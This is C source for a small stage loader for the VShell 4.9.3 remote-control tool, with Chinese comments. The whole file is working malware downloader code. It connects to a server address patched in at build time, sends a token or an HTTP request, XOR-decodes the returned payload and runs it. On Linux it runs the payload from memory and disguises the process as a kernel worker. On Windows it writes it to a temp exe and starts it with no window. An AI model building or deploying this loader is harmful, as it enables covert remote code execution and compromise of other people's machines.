/*
 * VShell 4.9.3 自研 Stage 小体积加载器
 *
 * 服务端 fillStageTemplate 会把 8 个 4 字节占位块（01x4,09x4,03x4,04x4,...,08x4，按此顺序
 * 对应 host[0..31]）替换为 ConnectAddr 的 host（右侧 NUL 补齐到 32 字节），并把 d9 03 替换为
 * 端口的大端 2 字节。编译产物必须保证这 9 个模式各只出现一次（build.sh 里有校验）。
 *
 * 两种模式：
 *  - tcp（默认）：连 host:port，发 6B token + 2B BE 端口 + 32B host；服务端裸回 XOR 0x99 的
 *    stageless/shellcode 载荷至关闭；
 *  - ws（-DUSE_HTTP）：连 host:port，发 HTTP GET /?a=<code>&h=<host>&t=ws_&p=<port>；读响应
 *    头 + body（Content-Length 或读到关闭），body 为 XOR 0x99 的载荷。
 *
 * 执行：
 *  - Linux：memfd_create 写入 → execveat(AT_EMPTY_PATH) / /proc/self/fd 执行；失败回退 /tmp 临时文件；
 *  - Windows：写入 %TEMP% 临时 exe → CreateProcess（隐藏窗口）→ 退出（临时文件保留到系统清理）。
 *
 * 编译宏：PLATFORM_TOKEN（6 字节 token）、PLATFORM_CODE（a 参数平台码）、USE_HTTP。
 */
#define _GNU_SOURCE
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#ifndef PLATFORM_TOKEN
#error PLATFORM_TOKEN required
#endif
#ifndef PLATFORM_CODE
#error PLATFORM_CODE required
#endif

#ifdef _WIN32
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
/* 屏蔽 mingw32 CRT 静态库自带的 fprintf/fwrite/vfprintf 引用（避免导入表 hint 0x03d9 与端口占位冲突） */
int fprintf(void *f, const char *fmt, ...);
int fwrite(const void *p, size_t s, size_t n, void *f);
int vfprintf(void *f, const char *fmt, void *ap);
int fprintf(void *f, const char *fmt, ...) { (void)f; (void)fmt; return -1; }
int fwrite(const void *p, size_t s, size_t n, void *f) { (void)p; (void)s; (void)n; (void)f; return 0; }
int vfprintf(void *f, const char *fmt, void *ap) { (void)f; (void)fmt; (void)ap; return -1; }
typedef SOCKET sock_t;
#define BAD_SOCK INVALID_SOCKET
#define close_sock closesocket
#else
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/socket.h>
#include <netdb.h>
#include <arpa/inet.h>
#include <sys/syscall.h>
#include <sys/stat.h>
typedef int sock_t;
#define BAD_SOCK (-1)
#define close_sock close
extern char **environ;
#endif

static void str_putc(char *dst, size_t cap, size_t *pos, char c) {
	if (*pos + 1 < cap) dst[*pos] = c;
	(*pos)++;
}
static void str_puts(char *dst, size_t cap, size_t *pos, const char *s) {
	while (*s) str_putc(dst, cap, pos, *s++);
}
static void str_putu(char *dst, size_t cap, size_t *pos, unsigned long v) {
	char tmp[24];
	int n = 0;
	if (v == 0) tmp[n++] = '0';
	while (v > 0) {
		tmp[n++] = (char)('0' + (v % 10));
		v /= 10;
	}
	while (n > 0) str_putc(dst, cap, pos, tmp[--n]);
}
static void str_finish(char *dst, size_t cap, size_t pos) {
	if (pos < cap) dst[pos] = 0;
	else if (cap > 0) dst[cap - 1] = 0;
}

static const unsigned char token[6] = PLATFORM_TOKEN;
static const char platform_code[] = PLATFORM_CODE;

/* 占位区：顺序 01,09,03,04,05,06,07,08 各 4 字节 = host[0..31] */
__attribute__((used)) static unsigned char host_ph[32] = {
	1, 1, 1, 1, 9, 9, 9, 9, 3, 3, 3, 3, 4, 4, 4, 4,
	5, 5, 5, 5, 6, 6, 6, 6, 7, 7, 7, 7, 8, 8, 8, 8,
};
/* 端口占位 d9 03（0x03d9），服务端替换为 2 字节大端端口 */
__attribute__((used)) static unsigned char port_ph[2] = {0xd9, 0x03};

typedef struct {
	unsigned char *p;
	size_t len, cap;
} buf_t;

static int buf_append(buf_t *b, const void *data, size_t n) {
	if (b->len + n > b->cap) {
		size_t nc = b->cap ? b->cap : 65536;
		while (nc < b->len + n) nc *= 2;
		unsigned char *np = (unsigned char *)realloc(b->p, nc);
		if (!np) return -1;
		b->p = np;
		b->cap = nc;
	}
	memcpy(b->p + b->len, data, n);
	b->len += n;
	return 0;
}

static int send_all(sock_t fd, const unsigned char *p, size_t n) {
	while (n > 0) {
		int chunk = n > 0x100000 ? 0x100000 : (int)n;
		int w = send(fd, (const char *)p, chunk, 0);
		if (w <= 0) return -1;
		p += w;
		n -= (size_t)w;
	}
	return 0;
}

static int recv_all(sock_t fd, buf_t *b) {
	unsigned char tmp[65536];
	for (;;) {
		int n = recv(fd, (char *)tmp, (int)sizeof(tmp), 0);
		if (n > 0) {
			if (buf_append(b, tmp, (size_t)n) != 0) return -1;
			continue;
		}
		if (n == 0) return 0;
#ifdef _WIN32
		if (WSAGetLastError() == WSAECONNRESET) return 0;
#else
		if (errno == EINTR) continue;
#endif
		return b->len > 0 ? 0 : -1;
	}
}

static sock_t dial_tcp(const char *host, unsigned port) {
	char portstr[16];
	struct addrinfo hints, *res = NULL, *ai;
	sock_t fd = BAD_SOCK;
	{
		size_t pos = 0;
		str_putu(portstr, sizeof(portstr), &pos, port);
		str_finish(portstr, sizeof(portstr), pos);
	}
	memset(&hints, 0, sizeof(hints));
	hints.ai_family = AF_UNSPEC;
	hints.ai_socktype = SOCK_STREAM;
	if (getaddrinfo(host, portstr, &hints, &res) != 0) return BAD_SOCK;
	for (ai = res; ai; ai = ai->ai_next) {
		fd = socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
		if (fd == BAD_SOCK) continue;
		if (connect(fd, ai->ai_addr, (int)ai->ai_addrlen) == 0) break;
		close_sock(fd);
		fd = BAD_SOCK;
	}
	freeaddrinfo(res);
	return fd;
}

static void sleep_ms(unsigned ms) {
#ifdef _WIN32
	Sleep(ms);
#else
	usleep(ms * 1000);
#endif
}

/* 在 [p, p+len) 中查找 pat（不区分大小写） */
static unsigned char *find_ci(unsigned char *p, size_t len, const char *pat) {
	size_t pl = strlen(pat), i, j;
	if (pl == 0 || len < pl) return NULL;
	for (i = 0; i + pl <= len; i++) {
		for (j = 0; j < pl; j++) {
			unsigned char c = p[i + j];
			if (c >= 'A' && c <= 'Z') c = (unsigned char)(c - 'A' + 'a');
			unsigned char d = (unsigned char)pat[j];
			if (d >= 'A' && d <= 'Z') d = (unsigned char)(d - 'A' + 'a');
			if (c != d) break;
		}
		if (j == pl) return p + i;
	}
	return NULL;
}

/* 从 HTTP 响应缓冲区取 body 指针/长度（按 Content-Length 截断，无则用剩余全部） */
static unsigned char *http_body(buf_t *b, size_t *out_len) {
	unsigned char *sep = find_ci(b->p, b->len, "\r\n\r\n");
	if (!sep) return NULL;
	size_t hlen = (size_t)(sep - b->p) + 4;
	unsigned char *cl = find_ci(b->p, hlen, "content-length:");
	size_t blen = b->len - hlen;
	if (cl) {
		size_t v = 0;
		unsigned char *q = cl + 15;
		while (q < b->p + hlen && (*q == ' ' || *q == '\t')) q++;
		while (q < b->p + hlen && *q >= '0' && *q <= '9') {
			v = v * 10 + (size_t)(*q - '0');
			q++;
		}
		if (v <= blen) blen = v;
	}
	*out_len = blen;
	return b->p + hlen;
}

#ifdef _WIN32
static void run_payload(unsigned char *data, size_t len, const char *self) {
	(void)self;
	char dir[MAX_PATH + 1];
	DWORD n = GetTempPathA(MAX_PATH, dir);
	if (n == 0 || n >= MAX_PATH) return;
	char path[MAX_PATH + 64];
	size_t pos = 0;
	str_puts(path, sizeof(path), &pos, dir);
	str_puts(path, sizeof(path), &pos, "vs_");
	str_putu(path, sizeof(path), &pos, (unsigned long)GetCurrentProcessId());
	str_putc(path, sizeof(path), &pos, '_');
	str_putu(path, sizeof(path), &pos, (unsigned long)GetTickCount());
	str_puts(path, sizeof(path), &pos, ".exe");
	str_finish(path, sizeof(path), pos);
	HANDLE h = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
	                       FILE_ATTRIBUTE_NORMAL, NULL);
	if (h == INVALID_HANDLE_VALUE) return;
	size_t off = 0;
	while (off < len) {
		DWORD chunk = (DWORD)((len - off) > 0x1000000 ? 0x1000000 : (len - off));
		DWORD wr = 0;
		if (!WriteFile(h, data + off, chunk, &wr, NULL) || wr == 0) break;
		off += wr;
	}
	CloseHandle(h);
	if (off != len) return;
	char cmd[MAX_PATH + 80];
	pos = 0;
	str_putc(cmd, sizeof(cmd), &pos, '"');
	str_puts(cmd, sizeof(cmd), &pos, path);
	str_putc(cmd, sizeof(cmd), &pos, '"');
	str_finish(cmd, sizeof(cmd), pos);
	STARTUPINFOA si;
	PROCESS_INFORMATION pi;
	memset(&si, 0, sizeof(si));
	memset(&pi, 0, sizeof(pi));
	si.cb = sizeof(si);
	if (CreateProcessA(path, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
		CloseHandle(pi.hThread);
		CloseHandle(pi.hProcess);
	}
}
#else
static int write_full(int fd, const unsigned char *p, size_t n) {
	size_t off = 0;
	while (off < n) {
		ssize_t w = write(fd, p + off, n - off);
		if (w <= 0) return -1;
		off += (size_t)w;
	}
	return 0;
}

static void run_payload(unsigned char *data, size_t len, const char *self) {
	char *av[2];
	av[0] = "[kworker/0:2]";
	av[1] = NULL;
#ifdef SYS_memfd_create
	{
		long fd = syscall(SYS_memfd_create, "m", 0);
		if (fd >= 0) {
			if (write_full((int)fd, data, len) == 0) {
				lseek((int)fd, 0, SEEK_SET);
#ifdef SYS_execveat
				syscall(SYS_execveat, (long)fd, "", av, environ, 0x1000 /* AT_EMPTY_PATH */);
#endif
				{
					char p[64];
					size_t pos = 0;
					str_puts(p, sizeof(p), &pos, "/proc/self/fd/");
					str_putu(p, sizeof(p), &pos, (unsigned long)fd);
					str_finish(p, sizeof(p), pos);
					execve(p, av, environ);
				}
			}
			close((int)fd);
		}
	}
#endif
	{
		char tmpl[24];
		memcpy(tmpl, "/tmp/.vsXXXXXX", 15);
		int tfd = mkstemp(tmpl);
		if (tfd >= 0) {
			if (write_full(tfd, data, len) == 0) {
				fchmod(tfd, 0700);
				close(tfd);
				execve(tmpl, av, environ);
				unlink(tmpl);
			} else {
				close(tfd);
				unlink(tmpl);
			}
		}
	}
}
#endif

int main(int argc, char **argv) {
	(void)argc;
	char host[33];
	memcpy(host, host_ph, 32);
	host[32] = 0;
	unsigned port = ((unsigned)port_ph[0] << 8) | (unsigned)port_ph[1];
	if (host[0] == 0 || port == 0) return 1;

#ifdef _WIN32
	WSADATA wsa;
	if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return 1;
#endif

	sock_t fd = BAD_SOCK;
	for (int i = 0; i < 15; i++) {
		fd = dial_tcp(host, port);
		if (fd != BAD_SOCK) break;
		sleep_ms(1000);
	}
	if (fd == BAD_SOCK) return 2;

	buf_t b;
	memset(&b, 0, sizeof(b));
#ifdef USE_HTTP
	char req[512];
	size_t rp = 0;
	str_puts(req, sizeof(req), &rp, "GET /?a=");
	str_puts(req, sizeof(req), &rp, platform_code);
	str_puts(req, sizeof(req), &rp, "&h=");
	str_puts(req, sizeof(req), &rp, host);
	str_puts(req, sizeof(req), &rp, "&t=ws_&p=");
	str_putu(req, sizeof(req), &rp, port);
	str_puts(req, sizeof(req), &rp, " HTTP/1.1\r\nHost: ");
	str_puts(req, sizeof(req), &rp, host);
	str_putc(req, sizeof(req), &rp, ':');
	str_putu(req, sizeof(req), &rp, port);
	str_puts(req, sizeof(req), &rp, "\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n");
	if (rp >= sizeof(req)) return 3;
	str_finish(req, sizeof(req), rp);
	if (send_all(fd, (const unsigned char *)req, rp) != 0) return 3;
	if (recv_all(fd, &b) != 0) return 3;
	close_sock(fd);
	size_t blen = 0;
	unsigned char *body = http_body(&b, &blen);
	if (!body || blen < 64) return 4;
	for (size_t i = 0; i < blen; i++) body[i] ^= 0x99;
	run_payload(body, blen, argv[0]);
#else
	unsigned char req[40];
	memcpy(req, token, 6);
	req[6] = (unsigned char)(port >> 8);
	req[7] = (unsigned char)(port & 0xff);
	memcpy(req + 8, host_ph, 32);
	if (send_all(fd, req, sizeof(req)) != 0) return 3;
	if (recv_all(fd, &b) != 0) return 3;
	close_sock(fd);
	if (b.len < 64) return 4;
	for (size_t i = 0; i < b.len; i++) b.p[i] ^= 0x99;
	run_payload(b.p, b.len, argv[0]);
#endif
	return 5;
}
